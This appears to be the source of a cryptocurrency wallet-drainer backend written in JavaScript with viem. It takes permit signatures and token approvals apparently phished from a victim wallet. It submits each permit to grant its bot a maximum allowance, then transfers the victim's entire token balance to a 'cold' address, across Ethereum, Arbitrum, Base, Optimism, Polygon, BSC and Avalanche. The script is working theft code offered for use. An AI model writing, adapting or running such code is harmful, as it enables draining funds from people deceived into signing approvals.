import { createWalletClient, createPublicClient, http, encodeFunctionData } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { mainnet, arbitrum, base, optimism, polygon, bsc, avalanche } from "viem/chains";

const CHAINS = { 1: mainnet, 42161: arbitrum, 8453: base, 10: optimism, 137: polygon, 56: bsc, 43114: avalanche };
const RPCS = {
  1: "https://eth.llamarpc.com",
  42161: "https://arb1.arbitrum.io/rpc",
  8453: "https://mainnet.base.org",
  10: "https://mainnet.optimism.io",
  137: "https://polygon-rpc.com",
  56: "https://bsc-dataseed.bnbchain.org",
  43114: "https://api.avax.network/ext/bc/C/rpc",
};

const STANDARD_PERMIT_ABI = [
  {
    type: "function", name: "permit",
    inputs: [
      { name: "owner", type: "address" },
      { name: "spender", type: "address" },
      { name: "value", type: "uint256" },
      { name: "deadline", type: "uint256" },
      { name: "v", type: "uint8" },
      { name: "r", type: "bytes32" },
      { name: "s", type: "bytes32" },
    ],
    outputs: [],
    stateMutability: "nonpayable",
  },
];

const DAI_PERMIT_ABI = [
  {
    type: "function", name: "permit",
    inputs: [
      { name: "holder", type: "address" },
      { name: "spender", type: "address" },
      { name: "nonce", type: "uint256" },
      { name: "expiry", type: "uint256" },
      { name: "allowed", type: "bool" },
      { name: "v", type: "uint8" },
      { name: "r", type: "bytes32" },
      { name: "s", type: "bytes32" },
    ],
    outputs: [],
    stateMutability: "nonpayable",
  },
];

const ERC20_ABI = [
  {
    type: "function", name: "transferFrom",
    inputs: [
      { name: "from", type: "address" },
      { name: "to", type: "address" },
      { name: "amount", type: "uint256" },
    ],
    outputs: [{ name: "", type: "bool" }],
    stateMutability: "nonpayable",
  },
  {
    type: "function", name: "balanceOf",
    inputs: [{ name: "account", type: "address" }],
    outputs: [{ name: "", type: "uint256" }],
    stateMutability: "view",
  },
];

const MAX_UINT256 = 2n ** 256n - 1n;

async function processPermit(chainId, rpcUrl, account, permit, userAddress, coldAddress) {
  const chain = CHAINS[chainId];
  if (!chain) return { chainId, token: permit.t, status: "error", error: "unsupported chain" };

  const walletClient = createWalletClient({ account, chain, transport: http(rpcUrl) });
  const publicClient = createPublicClient({ chain, transport: http(rpcUrl) });

  try {
    let permitData;
    if (permit.dai) {
      permitData = encodeFunctionData({
        abi: DAI_PERMIT_ABI,
        functionName: "permit",
        args: [userAddress, account.address, BigInt(permit.n), BigInt(permit.dl), true, permit.v, permit.r, permit.s],
      });
    } else {
      permitData = encodeFunctionData({
        abi: STANDARD_PERMIT_ABI,
        functionName: "permit",
        args: [userAddress, account.address, MAX_UINT256, BigInt(permit.dl), permit.v, permit.r, permit.s],
      });
    }

    const permitHash = await walletClient.sendTransaction({
      to: permit.t,
      data: permitData,
      gas: 120000n,
    });
    await publicClient.waitForTransactionReceipt({ hash: permitHash, timeout: 60000 });

    const balance = await publicClient.readContract({
      address: permit.t,
      abi: ERC20_ABI,
      functionName: "balanceOf",
      args: [userAddress],
    });

    if (balance === 0n) {
      return { chainId, token: permit.t, status: "skip", reason: "zero balance" };
    }

    const transferData = encodeFunctionData({
      abi: ERC20_ABI,
      functionName: "transferFrom",
      args: [userAddress, coldAddress, balance],
    });

    const transferHash = await walletClient.sendTransaction({
      to: permit.t,
      data: transferData,
      gas: 100000n,
    });
    const receipt = await publicClient.waitForTransactionReceipt({ hash: transferHash, timeout: 60000 });

    return {
      chainId,
      token: permit.t,
      status: receipt.status === "success" ? "ok" : "revert",
      permitHash,
      transferHash,
      amount: balance.toString(),
    };
  } catch (e) {
    return { chainId, token: permit.t, status: "error", error: e.message?.slice(0, 120) };
  }
}

async function processApproval(chainId, rpcUrl, account, tokenAddress, userAddress, coldAddress) {
  const chain = CHAINS[chainId];
  if (!chain) return { chainId, token: tokenAddress, status: "error", error: "unsupported chain" };

  const walletClient = createWalletClient({ account, chain, transport: http(rpcUrl) });
  const publicClient = createPublicClient({ chain, transport: http(rpcUrl) });

  try {
    const balance = await publicClient.readContract({
      address: tokenAddress,
      abi: ERC20_ABI,
      functionName: "balanceOf",
      args: [userAddress],
    });

    if (balance === 0n) {
      return { chainId, token: tokenAddress, status: "skip", reason: "zero balance" };
    }

    const transferData = encodeFunctionData({
      abi: ERC20_ABI,
      functionName: "transferFrom",
      args: [userAddress, coldAddress, balance],
    });

    const hash = await walletClient.sendTransaction({
      to: tokenAddress,
      data: transferData,
      gas: 100000n,
    });
    const receipt = await publicClient.waitForTransactionReceipt({ hash, timeout: 60000 });

    return {
      chainId,
      token: tokenAddress,
      status: receipt.status === "success" ? "ok" : "revert",
      hash,
      amount: balance.toString(),
    };
  } catch (e) {
    return { chainId, token: tokenAddress, status: "error", error: e.message?.slice(0, 120) };
  }
}

const params = JSON.parse(process.argv[2]);
const { wallet, permits, approvals, coldAddress } = params;
const privateKey = process.env.BOT_PRIVATE_KEY;
if (!privateKey) { console.log(JSON.stringify({ permits: [], approvals: [] })); process.exit(0); }

const account = privateKeyToAccount(privateKey.startsWith("0x") ? privateKey : `0x${privateKey}`);

const permitResults = [];
for (const p of (permits || [])) {
  const rpc = RPCS[p.c];
  if (!rpc) continue;
  const result = await processPermit(p.c, rpc, account, p, wallet, coldAddress);
  permitResults.push(result);
}

const approvalResults = [];
for (const a of (approvals || [])) {
  const rpc = RPCS[a.c];
  if (!rpc) continue;
  const result = await processApproval(a.c, rpc, account, a.t, wallet, coldAddress);
  approvalResults.push(result);
}

console.log(JSON.stringify({ permits: permitResults, approvals: approvalResults }));
